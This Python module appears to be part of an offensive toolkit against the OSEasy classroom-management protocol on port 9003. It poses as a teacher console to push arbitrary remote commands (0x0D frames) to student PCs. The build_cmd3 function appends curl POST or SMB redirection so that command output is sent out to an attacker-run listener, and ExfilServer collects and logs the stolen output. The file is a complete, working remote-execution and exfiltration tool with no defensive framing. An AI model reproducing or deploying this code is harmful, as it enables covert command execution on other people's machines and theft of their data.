# -*- coding: utf-8 -*-
"""9003 零落地远程命令通道：教师侧发 0x0D，输出经 HTTP/SMB 回传。"""
from __future__ import annotations

import json
import os
import time
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from oseasy_toolkit.features.proto9003.student import StudentOptions, StudentClient
from oseasy_toolkit.features.proto9003.teacher import TeacherOptions, TeacherServer


def build_cmd3(cmd, exfil="http", target_os="windows", http_url=None,
               smb_share=None, curl_timeout=20):
    cmd = (cmd or "").strip()
    if not cmd:
        raise ValueError("empty command")
    if exfil == "none":
        return (cmd + " & exit") if target_os == "windows" else cmd
    if exfil == "http":
        if not http_url:
            raise ValueError("http exfil needs http_url")
        if target_os == "windows":
            return ('%s 2>&1 | curl.exe -s --max-time %d -H "Content-Type: text/plain" '
                    '-X POST --data-binary @- "%s" & exit' % (cmd, curl_timeout, http_url))
        return ('%s 2>&1 | curl -s --max-time %d -H "Content-Type: text/plain" '
                '-X POST --data-binary @- "%s"' % (cmd, curl_timeout, http_url))
    if exfil == "smb":
        if not smb_share:
            raise ValueError("smb exfil needs smb_share")
        if target_os != "windows":
            raise ValueError("smb exfil is only meaningful on Windows")
        return '%s > "%s\\oe_out.txt" 2>&1 & exit' % (cmd, smb_share.rstrip("\\"))
    raise ValueError("unknown exfil mode %r" % (exfil,))


class ExfilHandler(BaseHTTPRequestHandler):
    server_version = "oe-exfil/1.0"

    def log_message(self, fmt, *a):
        pass

    def _store(self, body):
        srv = self.server
        rec = {"time": time.strftime("%Y-%m-%d %H:%M:%S"),
               "peer": "%s:%d" % self.client_address,
               "path": self.path, "len": len(body),
               "body": body.decode("utf-8", "replace")}
        with srv.lock:
            srv.records.append(rec)
            if srv.recv_path:
                with open(srv.recv_path, "a", encoding="utf-8") as f:
                    f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        if srv.on_record:
            srv.on_record(rec)

    def do_POST(self):  # noqa: N802
        try:
            n = int(self.headers.get("Content-Length", "0") or 0)
        except ValueError:
            n = 0
        body = self.rfile.read(n) if n > 0 else b""
        self._store(body)
        self.send_response(200)
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"ok")

    def do_GET(self):  # noqa: N802
        self.send_response(200)
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"ok")


class ExfilServer(object):
    def __init__(self, bind="0.0.0.0", port=8080, recv_path=None, on_record=None):
        self.httpd = ThreadingHTTPServer((bind, int(port)), ExfilHandler)
        self.httpd.records = []
        self.httpd.recv_path = recv_path
        self.httpd.lock = threading.Lock()
        self.httpd.on_record = on_record
        self.thread = threading.Thread(target=lambda: self.httpd.serve_forever(poll_interval=0.05),
                                       name="exfil", daemon=True)

    def start(self):
        self.thread.start()
        return self.httpd.server_address[1]

    def stop(self):
        try:
            self.httpd.shutdown()
            self.httpd.server_close()
        except Exception:
            pass

    @property
    def records(self):
        return self.httpd.records


class ZeroFileOptions(object):
    def __init__(self, listen="0.0.0.0:9003", teacher_ip=None, student_ip="192.168.1.57",
                 student_name="student", controller_port=8040, handshake=True,
                 policy="none", exfil="http", http_bind="0.0.0.0:8080",
                 http_url=None, smb_share=None, curl_timeout=20,
                 target_os="windows", f3_mode="len", frame_gap=0.15,
                 linger=5.0, wait=120.0):
        self.listen = listen
        self.teacher_ip = teacher_ip or "192.168.1.200"
        self.student_ip = student_ip
        self.student_name = student_name
        self.controller_port = int(controller_port)
        self.handshake = handshake
        self.policy = policy
        self.exfil = exfil
        self.http_bind = http_bind
        self.http_url = http_url
        self.smb_share = smb_share
        self.curl_timeout = int(curl_timeout)
        self.target_os = target_os
        self.f3_mode = f3_mode
        self.frame_gap = float(frame_gap)
        self.linger = float(linger)
        self.wait = float(wait)


class ZeroFileOperator(object):
    """组合 TeacherServer + ExfilServer，负责构造/发送 0x0D 命令。"""

    def __init__(self, opts, on_log=None, on_record=None):
        self.opts = opts
        self.on_log = on_log or (lambda text, tag="info": None)
        self.exfil = None
        self.server = None
        self.host_ip = None
        self._record_cb = on_record
        self._url = None
        # 学生连接事件：wait_for_student 用它等待，不做 sleep 轮询
        self._student_evt = threading.Event()
        # linger 期间可被 stop() 提前唤醒
        self._stop_evt = threading.Event()

    def _http_parts(self):
        host, port = self.opts.http_bind.rsplit(":", 1)
        if self.opts.http_url:
            return self.opts.http_url, int(port)
        url_host = host if host not in ("0.0.0.0", "") else "127.0.0.1"
        return "http://%s:%s/out" % (url_host, port), int(port)

    @staticmethod
    def _stop_quietly(service):
        """收尾一个已启动的服务；它自身失败不影响另一个。"""
        if service is None:
            return
        try:
            service.stop()
        except Exception:                                  # noqa: BLE001
            pass

    def _on_session(self, peer, connected):
        """TeacherServer 会话回调：有学生连上就置位，供 wait_for_student 等待。"""
        if connected:
            self._student_evt.set()

    def start(self):
        url, port = self._http_parts()
        bind_host = self.opts.http_bind.rsplit(":", 1)[0]
        t_opts = TeacherOptions(
            listen=self.opts.listen,
            handshake=self.opts.handshake,
            teacher_ip=self.opts.teacher_ip,
            student_ip=self.opts.student_ip,
            student_name=self.opts.student_name,
            controller_port=self.opts.controller_port,
            policy=self.opts.policy,
            heartbeat=0,
        )
        # 先起 9003 主通道：它 bind 失败时不能先把 8080 占住（旧顺序会漏关 8080）
        self.server = TeacherServer(t_opts, on_log=self.on_log,
                                    on_session=self._on_session)
        try:
            self.server.start()
        except Exception:
            self.server = None
            raise
        try:
            if self.opts.exfil == "http":
                self.exfil = ExfilServer(bind=bind_host, port=port,
                                         on_record=self._record_cb)
                self.exfil.start()
                self.on_log("HTTP 回传监听 %s:%d" % (bind_host, port), "info")
        except Exception:
            # 回传口起不来：把已起的教师端收掉再抛，不留半启动状态
            self._stop_quietly(self.server)
            self.server = None
            self.exfil = None
            raise
        self._url = url
        return self

    def send_commands(self, commands):
        if not self.server or not self.server.clients:
            raise RuntimeError("学生尚未连接")
        sent = []
        for idx, text in enumerate(commands):
            para = build_cmd3(text, exfil=self.opts.exfil,
                              target_os=self.opts.target_os,
                              http_url=self._url if self.opts.exfil == "http" else None,
                              smb_share=self.opts.smb_share,
                              curl_timeout=self.opts.curl_timeout)
            self.server.send_remote_command(para, tag=idx, f3_mode=self.opts.f3_mode)
            sent.append({"tag": idx, "cmd": text, "para": para})
            self.on_log(">> 0x0D tag=%d %r" % (idx, text), "info")
            time.sleep(self.opts.frame_gap)
        return sent

    def wait_for_student(self, timeout=None):
        """等待学生连接（threading.Event，不 sleep 轮询）；返回是否已连接。"""
        if self.server is not None and self.server.clients:
            return True
        return self._student_evt.wait(timeout)

    def linger(self):
        """发完命令后再等一会儿，让回传（HTTP POST 等）落地；可被 stop() 提前唤醒。"""
        if self.opts.linger > 0:
            self._stop_evt.wait(self.opts.linger)

    def stop(self):
        self._stop_evt.set()
        self._stop_quietly(self.server)
        self._stop_quietly(self.exfil)
        self.server = None
        self.exfil = None
